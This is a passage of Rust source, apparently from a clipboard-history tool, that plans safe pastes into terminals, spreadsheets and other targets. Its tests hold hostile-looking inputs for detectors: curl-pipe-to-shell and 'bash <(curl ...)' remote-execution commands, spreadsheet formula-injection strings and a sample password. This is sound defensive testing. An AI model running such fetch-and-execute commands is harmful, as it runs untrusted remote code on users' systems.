        PasteTarget::PlainText => {}
    }

    if work.chars().count() > 100_000 {
        plan.warn(
            "very-large",
            format!(
                "paste is {} characters; some destinations truncate",
                work.chars().count()
            ),
            PasteRisk::Medium,
        );
    }

    // Final gate: an adjustment must never produce a secret.
    if looks_sensitive(&work) {
        plan.suggested_text = String::new();
        plan.changed = true;
        plan.warn(
            "sensitive-output",
            "adjusted text would look sensitive; paste is blocked".into(),
            PasteRisk::Blocked,
        );
        return Ok(plan);
    }
    plan.changed = work != text;
    plan.suggested_text = work;
    Ok(plan)
}

/// Plan a paste of one history entry. Sensitive entries are
/// refused with an error (not a blocked plan) so no caller
/// can mistake the refusal for a pasteable suggestion.
pub fn plan_paste(entry: &Entry, target: PasteTarget) -> Result<PastePlan, String> {
    if entry.is_sensitive() {
        return Err("refused: sensitive entries are never paste-planned".into());
    }
    plan_paste_text(&entry.text, target)
}

// ---------------------------------------------------------------------
// Multi-entry paste sequences
// ---------------------------------------------------------------------

/// How sequence items are joined.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SequenceSeparator {
    Newline,
    BlankLine,
    Comma,
    Semicolon,
    Space,
}

impl SequenceSeparator {
    pub fn token(self) -> &'static str {
        match self {
            SequenceSeparator::Newline => "newline",
            SequenceSeparator::BlankLine => "blank-line",
            SequenceSeparator::Comma => "comma",
            SequenceSeparator::Semicolon => "semicolon",
            SequenceSeparator::Space => "space",
        }
    }

    pub fn from_token(token: &str) -> Option<SequenceSeparator> {
        match token.trim().to_ascii_lowercase().as_str() {
            "newline" | "lines" => Some(SequenceSeparator::Newline),
            "blank-line" | "paragraph" => Some(SequenceSeparator::BlankLine),
            "comma" => Some(SequenceSeparator::Comma),
            "semicolon" => Some(SequenceSeparator::Semicolon),
            "space" => Some(SequenceSeparator::Space),
            _ => None,
        }
    }

    fn text(self) -> &'static str {
        match self {
            SequenceSeparator::Newline => "\n",
            SequenceSeparator::BlankLine => "\n\n",
            SequenceSeparator::Comma => ", ",
            SequenceSeparator::Semicolon => "; ",
            SequenceSeparator::Space => " ",
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct PasteSequenceOptions {
    pub separator: SequenceSeparator,
    /// Drop exact duplicate suggestions after the first.
    pub dedupe: bool,
    /// Paste oldest-first instead of the given order (history
    /// order is newest-first; a sequence often wants the
    /// order things were copied).
    pub reverse: bool,
}

impl Default for PasteSequenceOptions {
    fn default() -> Self {
        Self {
            separator: SequenceSeparator::Newline,
            dedupe: true,
            reverse: false,
        }
    }
}

/// Plan for pasting several entries as one block. Sensitive
/// entries are withheld (counted for the caller, who selected
/// the ids and can already see the sensitive flag in list
/// views; their content is never included or grouped).
/// Hand-written `Debug`: payload text must never ride a
/// `{:?}` into logs (proof rounds 10-12). Counts only.
impl std::fmt::Debug for PasteSequencePlan {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("PasteSequencePlan")
            .field("target", &self.target)
            .field("suggested_bytes", &self.suggested_text.len())
            .field("included_ids", &self.included_ids)
            .field("withheld_sensitive", &self.withheld_sensitive)
            .field("skipped_duplicates", &self.skipped_duplicates)
            .field("skipped_blocked", &self.skipped_blocked)
            .field("risk", &self.risk)
            .field("warnings", &self.warnings.len())
            .finish()
    }
}

#[derive(Clone, PartialEq, Eq)]
pub struct PasteSequencePlan {
    pub target: PasteTarget,
    pub suggested_text: String,
    pub included_ids: Vec<u64>,
    pub withheld_sensitive: usize,
    pub skipped_duplicates: usize,
    pub skipped_blocked: usize,
    pub risk: PasteRisk,
    pub warnings: Vec<PasteWarning>,
}

impl PasteSequencePlan {
    pub fn summary(&self) -> String {
        format!(
            "paste {} entr{} into {}: {} risk, {} withheld, {} duplicate(s) skipped",
            self.included_ids.len(),
            if self.included_ids.len() == 1 {
                "y"
            } else {
                "ies"
            },
            self.target.label(),
            self.risk.label(),
            self.withheld_sensitive,
            self.skipped_duplicates
        )
    }
}

/// Plan a multi-entry paste. Each entry is planned for the
/// target individually first (so formula cells, tracking
/// parameters and terminal newlines are handled per entry),
/// then joined. The joined result is re-checked: if it would
/// look sensitive, the whole sequence is blocked.
pub fn plan_paste_sequence(
    entries: &[&Entry],
    target: PasteTarget,
    options: PasteSequenceOptions,
) -> Result<PasteSequencePlan, String> {
    if entries.len() > MAX_SEQUENCE_ENTRIES {
        return Err(format!(
            "{} entries; the sequence limit is {MAX_SEQUENCE_ENTRIES}",
            entries.len()
        ));
    }
    let mut plan = PasteSequencePlan {
        target,
        suggested_text: String::new(),
        included_ids: Vec::new(),
        withheld_sensitive: 0,
        skipped_duplicates: 0,
        skipped_blocked: 0,
        risk: PasteRisk::Low,
        warnings: Vec::new(),
    };
    let ordered: Vec<&Entry> = if options.reverse {
        entries.iter().rev().copied().collect()
    } else {
        entries.to_vec()
    };
    let mut parts: Vec<String> = Vec::new();
    let mut seen_parts: std::collections::HashSet<String> = std::collections::HashSet::new();
    let mut parts_bytes = 0usize;
    for entry in ordered {
        if entry.is_sensitive() {
            plan.withheld_sensitive += 1;
            continue;
        }
        let single = plan_paste(entry, target)?;
        if single.risk == PasteRisk::Blocked {
            plan.skipped_blocked += 1;
            continue;
        }
        if single.risk > plan.risk {
            plan.risk = single.risk;
        }
        for warning in single.warnings {
            // Per-entry warnings are summarised by code so a
            // 100-entry sequence does not produce 100 copies.
            if !plan.warnings.iter().any(|w| w.code == warning.code) {
                plan.warnings.push(warning);
            }
        }
        if options.dedupe && seen_parts.contains(&single.suggested_text) {
            plan.skipped_duplicates += 1;
            continue;
        }
        // Aggregate budget enforced during planning, not
        // after a quadratic dedupe and a full join.
        parts_bytes = parts_bytes
            .saturating_add(single.suggested_text.len())
            .saturating_add(2);
        if parts_bytes > MAX_PASTE_BYTES {
            return Err(format!(
                "joined paste exceeds {MAX_PASTE_BYTES} bytes; the limit is {MAX_PASTE_BYTES}"
            ));
        }
        seen_parts.insert(single.suggested_text.clone());
        parts.push(single.suggested_text);
        plan.included_ids.push(entry.id);
    }
    if plan.withheld_sensitive > 0 {
        plan.warnings.push(PasteWarning {
            code: "sensitive-withheld",
            message: format!(
                "{} sensitive entr{} withheld from the sequence",
                plan.withheld_sensitive,
                if plan.withheld_sensitive == 1 {
                    "y"
                } else {
                    "ies"
                }
            ),
            risk: PasteRisk::Medium,
        });
        if plan.risk < PasteRisk::Medium {
            plan.risk = PasteRisk::Medium;
        }
    }
    let separator = if target.is_single_line()
        && matches!(
            options.separator,
            SequenceSeparator::Newline | SequenceSeparator::BlankLine
        ) {
        plan.warnings.push(PasteWarning {
            code: "separator-adjusted",
            message: format!(
                "separator changed to a space; {} accepts one line",
                target.label()
            ),
            risk: PasteRisk::Low,
        });
        " "
    } else {
        options.separator.text()
    };
    if target == PasteTarget::Terminal && parts.len() > 1 {
        plan.warnings.push(PasteWarning {
            code: "multiline-terminal",
            message: format!(
                "{} entries joined with line breaks; each may execute in the terminal",
                parts.len()
            ),
            risk: PasteRisk::High,
        });
        plan.risk = PasteRisk::High;
    }
    let joined = parts.join(separator);
    if joined.len() > MAX_PASTE_BYTES {
        return Err(format!(
            "joined paste is {} bytes; the limit is {MAX_PASTE_BYTES}",
            joined.len()
        ));
    }
    if looks_sensitive(&joined) {
        plan.risk = PasteRisk::Blocked;
        plan.warnings.push(PasteWarning {
            code: "sensitive-output",
            message: "joined paste would look sensitive; sequence blocked".into(),
            risk: PasteRisk::Blocked,
        });
        plan.included_ids.clear();
        return Ok(plan);
    }
    plan.suggested_text = joined;
    Ok(plan)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::Source;

    fn entry(id: u64, text: &str) -> Entry {
        Entry {
            id,
            text: text.to_string(),
            kind: crate::model::classify(text),
            pinned: false,
            created_unix: 1_700_000_000,
            source: Source::Manual,
            sensitive: false,
            copy_count: 0,
        }
    }

    #[test]
    fn terminal_plan_strips_newline_and_warns() {
        let plan = plan_paste_text("ls -la\n", PasteTarget::Terminal).unwrap();
        assert_eq!(plan.suggested_text, "ls -la");
        assert_eq!(plan.risk, PasteRisk::High);
        assert!(plan
            .warnings
            .iter()
            .any(|w| w.code == "trailing-newline-executes"));
        let multi = plan_paste_text("echo one\necho two", PasteTarget::Terminal).unwrap();
        assert!(multi
            .warnings
            .iter()
            .any(|w| w.code == "multiline-terminal"));
        let pipe =
            plan_paste_text("curl https://example.com/x | sh", PasteTarget::Terminal).unwrap();
        assert!(pipe.warnings.iter().any(|w| w.code == "pipe-to-shell"));
        let sudo = plan_paste_text("sudo systemctl restart x", PasteTarget::Terminal).unwrap();
        assert!(sudo.warnings.iter().any(|w| w.code == "privileged-command"));
        let calm = plan_paste_text("ls -la", PasteTarget::Terminal).unwrap();
        assert_eq!(calm.risk, PasteRisk::Low);
        assert!(!calm.changed);
    }

    #[test]
    fn spreadsheet_formula_injection_neutralised() {
        let plan =
            plan_paste_text("=SUM(A1:A2)\tplain\n@evil\t-2+3", PasteTarget::Spreadsheet).unwrap();
        assert!(plan.suggested_text.starts_with("'=SUM"));
        assert!(plan.suggested_text.contains("'@evil"));
        assert_eq!(plan.risk, PasteRisk::High);
        let numbers = plan_paste_text("-42\t3.5", PasteTarget::Spreadsheet).unwrap();
        assert_eq!(numbers.suggested_text, "-42\t3.5");
        assert_eq!(numbers.risk, PasteRisk::Low);
    }

    #[test]
    fn tracking_params_stripped_for_link_targets() {
        let url = "https://example.com/page?utm_source=news&id=abc&fbclid=xyz#top";
        let (cleaned, removed) = strip_tracking_params(url);
        assert_eq!(cleaned, "https://example.com/page?id=abc#top");
        assert_eq!(removed, vec!["utm_source", "fbclid"]);
        let plan = plan_paste_text(url, PasteTarget::ChatMessage).unwrap();
        assert_eq!(plan.suggested_text, "https://example.com/page?id=abc#top");
        assert!(plan
            .warnings
            .iter()
            .any(|w| w.code == "tracking-parameters"));
        let plain = plan_paste_text(url, PasteTarget::PlainText).unwrap();
        assert_eq!(plain.suggested_text, url);
        assert_eq!(plain.risk, PasteRisk::Medium);
        let (unchanged, none) = strip_tracking_params("not a url ?utm_source=x");
        assert_eq!(unchanged, "not a url ?utm_source=x");
        assert!(none.is_empty());
    }

    #[test]
    fn single_line_and_markdown_and_html_plans() {
        let search = plan_paste_text("line one\nline two\n", PasteTarget::SearchBox).unwrap();
        assert_eq!(search.suggested_text, "line one line two");
        let md = plan_paste_text("https://example.com/docs", PasteTarget::Markdown).unwrap();
        assert_eq!(md.suggested_text, "[example.com](https://example.com/docs)");
        let html = plan_paste_text("a < b & c\n\nsecond", PasteTarget::Html).unwrap();
        assert_eq!(
            html.suggested_text,
            "<p>a &lt; b &amp; c</p>\n<p>second</p>"
        );
        let code = plan_paste_text("let x = 1;  \n", PasteTarget::Code).unwrap();
        assert_eq!(code.suggested_text, "let x = 1;\n");
        let pipes = plan_paste_text("a | b\nc | d", PasteTarget::Markdown).unwrap();
        assert_eq!(pipes.suggested_text, "a \\| b\nc \\| d");
    }

    #[test]
    fn invisible_and_ansi_content_stripped() {
        let plan = plan_paste_text("safe\u{202e}txet\u{200b}", PasteTarget::Code).unwrap();
        assert!(!plan.suggested_text.contains('\u{202e}'));
        assert_eq!(plan.risk, PasteRisk::High);
        let (cleaned, removed) = strip_ansi_escapes("\u{1b}[31mred\u{1b}[0m plain");
        assert_eq!(cleaned, "red plain");
        assert_eq!(removed, 2);
        let osc = strip_ansi_escapes("\u{1b}]0;title\u{7}body");
        assert_eq!(osc.0, "body");
        let plan = plan_paste_text("\u{1b}[31mred\u{1b}[0m", PasteTarget::PlainText).unwrap();
        assert_eq!(plan.suggested_text, "red");
    }

    #[test]
    fn sensitive_paste_blocked_and_refused() {
        let secret = "password: hunter2secret";
        let plan = plan_paste_text(secret, PasteTarget::PlainText).unwrap();
        assert_eq!(plan.risk, PasteRisk::Blocked);
        assert!(plan.suggested_text.is_empty());
        let mut flagged = entry(1, "ordinary text");
        flagged.sensitive = true;
        assert!(plan_paste(&flagged, PasteTarget::PlainText).is_err());
        assert!(plan_paste(&entry(2, secret), PasteTarget::Terminal).is_err());
        assert!(plan_paste_text(&"x".repeat(MAX_PASTE_BYTES + 1), PasteTarget::PlainText).is_err());
    }

    #[test]
    fn sequence_withholds_sensitive_and_dedupes() {
        let a = entry(1, "alpha");
        let b = entry(2, "beta");
        let dup = entry(3, "alpha");
        let secret = entry(4, "password: hunter2secret");
        let plan = plan_paste_sequence(
            &[&a, &b, &dup, &secret],
            PasteTarget::PlainText,
            PasteSequenceOptions::default(),
        )
        .unwrap();
        assert_eq!(plan.suggested_text, "alpha\nbeta");
        assert_eq!(plan.included_ids, vec![1, 2]);
        assert_eq!(plan.withheld_sensitive, 1);
        assert_eq!(plan.skipped_duplicates, 1);
        assert!(!plan.suggested_text.contains("hunter2"));
        // Reverse + comma separator.
        let reversed = plan_paste_sequence(
            &[&a, &b],
            PasteTarget::PlainText,
            PasteSequenceOptions {
                separator: SequenceSeparator::Comma,
                dedupe: false,
                reverse: true,
            },
        )
        .unwrap();
        assert_eq!(reversed.suggested_text, "beta, alpha");
        // Single-line target adjusts the separator.
        let search = plan_paste_sequence(
            &[&a, &b],
            PasteTarget::SearchBox,
            PasteSequenceOptions::default(),
        )
        .unwrap();
        assert_eq!(search.suggested_text, "alpha beta");
        // Terminal sequences are high risk.
        let terminal = plan_paste_sequence(
            &[&a, &b],
            PasteTarget::Terminal,
            PasteSequenceOptions::default(),
        )
        .unwrap();
        assert_eq!(terminal.risk, PasteRisk::High);
    }

    #[test]
    fn remote_exec_wrapper_semantics_and_cap_shape() {
        // Wrapper detection is unchanged: a shell/eval/-c/
        // source word before the substitution on the same
        // line counts, a plain fetch does not, and a
        // wrapper on an earlier line does not carry over.
        for text in [
            "bash <(curl https://example.com/x)",
            "source <(wget https://example.com/x)",
            ". <(curl https://example.com/x)",
            "eval \"$(curl https://example.com/x)\"",
            "sh -c \"$(curl https://example.com/x)\"",
            "sudo bash <(curl https://example.com/x)",
        ] {
            assert!(remote_exec(text), "remote exec missed: {text:?}");
        }
        for text in [
            "echo \"$(curl https://example.com/x)\"",
            "diff <(curl https://example.com/x) <(curl https://example.com/y)",
            "bash\necho <(curl https://example.com/x)",
            "`curl https://example.com/x`",
        ] {
            assert!(!remote_exec(text), "plain fetch flagged: {text:?}");
        }
        // Cap shape: a repeated fetching substitution on
        // one line up to the paste cap must stay linear
        // (the backward wrapper scan is bounded), and a
        // real wrapper after the noise still counts.
        let noise = "`curl x ".repeat(MAX_PASTE_BYTES / 8);
        let start = std::time::Instant::now();
        assert!(!remote_exec(&noise));
        // Generous bound (the quadratic form took
        // minutes at this size); isolated runs are ~1s,
        // parallel suite load is not.
        assert!(
            start.elapsed() < std::time::Duration::from_secs(20),
            "remote_exec cap shape too slow: {:?}",
            start.elapsed()
        );
        let wrapped = format!("{noise}\nbash <(curl https://example.com/x)");
        assert!(remote_exec(&wrapped));
        // Spaceless cap shape: dense markers with no
        // whitespace at all, so the 16-word bound alone
        // still walks one giant word to offset 0 per
        // marker. The backward byte bound must keep
        // this linear-ish too, and a real wrapper after
        // the noise still counts.
        let dense = "`curl".repeat(MAX_PASTE_BYTES / 5);
        let start = std::time::Instant::now();
        assert!(!remote_exec(&dense));
        assert!(
            start.elapsed() < std::time::Duration::from_secs(20),
            "remote_exec spaceless cap shape too slow: {:?}",
            start.elapsed()
        );
        let wrapped = format!("{dense}\nbash <(curl https://example.com/x)");
        assert!(remote_exec(&wrapped));
    }

    #[test]
    fn remote_exec_backscan_byte_bound_guards() {
        // Normal wrappers with long-but-plausible
        // prefixes inside the byte window still fire:
        // a long shell path, and a shell/-c pair with a
        // long intervening word.
        let long_path = format!("/{}/bash <(curl https://example.com/x)", "a/".repeat(100));
        assert!(remote_exec(&long_path), "long shell path missed");
        let long_arg = format!(
            "sh -c {} \"$(curl https://example.com/x)\"",
            "x".repeat(300)
        );
        assert!(remote_exec(&long_arg), "shell/-c with long arg missed");
        // A shell path longer than the whole window
        // still fires: the cut word's final path
        // component is exact even when its start is
        // outside the window.
        let huge_path = format!("/{}/bash <(curl https://example.com/x)", "a/".repeat(600));
        assert!(remote_exec(&huge_path), "huge shell path missed");
        let huge_path_c = format!(
            "/{}/bash -c \"$(curl https://example.com/x)\"",
            "a/".repeat(600)
        );
        assert!(remote_exec(&huge_path_c), "huge shell path with -c missed");
        // Truncation must not invent a wrapper: a giant
        // spaceless word merely ending in eval/bash (no
        // whitespace or '/' before it) is not a wrapper
        // word, however the byte window cuts it.
        let glued_eval = format!("{}eval \"$(curl https://example.com/x)\"", "x".repeat(2000));
        assert!(!remote_exec(&glued_eval), "glued eval flagged");
        let glued_bash = format!("{}bash <(curl https://example.com/x)", "x".repeat(2000));
        assert!(!remote_exec(&glued_bash), "glued bash flagged");
        // A window cut landing inside a multi-byte char
        // is moved to a char boundary, never a panic,
        // at either parity.
        for extra in ["", "x"] {
            let wide = format!(
                "{extra}{} \"$(curl https://example.com/x)\"",
                "é".repeat(1500)
            );
            assert!(!remote_exec(&wide), "wide-char noise flagged");
        }
    }

    #[test]
    fn paste_target_tokens_round_trip() {
        for target in PasteTarget::ALL {
            assert_eq!(PasteTarget::from_token(target.token()), Some(target));
        }
        assert_eq!(PasteTarget::from_token("carrier-pigeon"), None);
        assert!(PasteTarget::AddressBar.is_single_line());
        assert!(!PasteTarget::Terminal.is_single_line());
        assert_eq!(
            SequenceSeparator::from_token("comma"),
            Some(SequenceSeparator::Comma)
        );
    }
}
